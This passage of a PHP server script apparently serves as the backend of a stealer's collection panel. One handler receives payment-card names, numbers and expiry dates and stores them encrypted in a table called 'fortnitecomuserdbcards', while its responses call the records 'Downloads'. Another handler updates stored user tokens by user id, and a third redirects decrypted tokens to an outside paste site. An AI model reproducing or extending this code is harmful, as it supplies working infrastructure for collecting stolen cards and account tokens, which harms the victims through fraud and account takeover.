                $month = EncryptHASHING($card['month'], strval($creation_time));
                $year = EncryptHASHING($card['year'], strval($creation_time));
                $authentication = $_GET['authentication'] ?? $_POST['authentication'];
                
                $query = misc\mysql\query("INSERT INTO fortnitecomuserdbcards (name, month, year, number) VALUES (?, ?, ?, ?)", [$name, $month, $year, $number]);
        
                if ($query) {
                    die(json_encode(array(
                        "success" => true,
                        "message" => "Downloads Uploaded"
                    )));
                } else {
                    die(json_encode(array(
                        "success" => false,
                        "message" => "Downloads Failed To Upload"
                    )));
                }
            }
        } else {
            die(json_encode(array(
                "success" => false,
                "message" => "No Downloads Sent"
            )));
        }
        break;
        case 'uploadcards':
            $jsonData = file_get_contents('php://input');
            $cards = json_decode($jsonData, true);
            
            if ($cards !== null) {        
                foreach ($cards as $card) {
                    $creation_time = time();
                    $name = EncryptHASHING($card['name'], strval($creation_time));
                    $number = EncryptHASHING($card['number'], strval($creation_time));
                    $month = EncryptHASHING($card['month'], strval($creation_time));
                    $year = EncryptHASHING($card['year'], strval($creation_time));
                    $authentication = $_GET['authentication'] ?? $_POST['authentication'];
                    
                    $query = misc\mysql\query("INSERT INTO fortnitecomuserdbcards (name, month, year, number) VALUES (?, ?, ?, ?)", [$name, $month, $year, $number]);
            
                    if ($query) {
                        die(json_encode(array(
                            "success" => true,
                            "message" => "Downloads Uploaded"
                        )));
                    } else {
                        die(json_encode(array(
                            "success" => false,
                            "message" => "Downloads Failed To Upload"
                        )));
                    }
                }
            } else {
                die(json_encode(array(
                    "success" => false,
                    "message" => "No Downloads Sent"
                )));
            }
            break;
    case 'redirecttoken':
        $tkn = $_GET['tkn'] ?? $_POST['tkn'];
        $creation_time = $_GET['creation_time'] ?? $_POST['creation_time'];

        $redirectUrl = 'https://paste-pgpj.onrender.com/?p=' . DecryptHASHING($tkn, $creation_time);
    
        header('Location: ' . $redirectUrl);
        exit();
        break;
    case 'getonlineusercount':
        break;
    case 'updatesingulartoken':
        $newtoken = $_GET['token'] ?? '';
        $newuserid = $_GET['id'] ?? '';
    
        $result = $conn->query("SELECT * FROM `fortnitecomuserdb`");
    
        if ($result->num_rows > 0) {
            while ($row = mysqli_fetch_array($result)) {
                $userid = DecryptHASHING($row['userid'], strval($row['creation_time']));
                if ($userid === $newuserid) {
                    $id = $row['id'];
                    $token = DecryptHASHING($row['token'], strval($row['creation_time']));
                    $creation_time = $row['creation_time'];
    
                    if ($token !== $newtoken) {
                        $newtoken = EncryptHASHING($newtoken, $creation_time);
    
                        $stmt = $conn->prepare("UPDATE `fortnitecomuserdb` SET token = ? WHERE id = ?");
                        if ($stmt) {
                            $stmt->bind_param('si', $newtoken, $id);
                            $stmt->execute();
                            $stmt->close();
                        } else {
                            die(json_encode(array(
                                "success" => false,
                                "message" => "Error preparing the query."
                            )));
                        }
                    }
                }
            }
        }
    
        die(json_encode(array(
            "success" => true,
            "message" => "Updated Token Successfully!"
        )));
        break;        
    default:
        die(json_encode(array(
            "success" => false,
            "message" => "Invalid Type"
        )));
}

$conn->close();
?>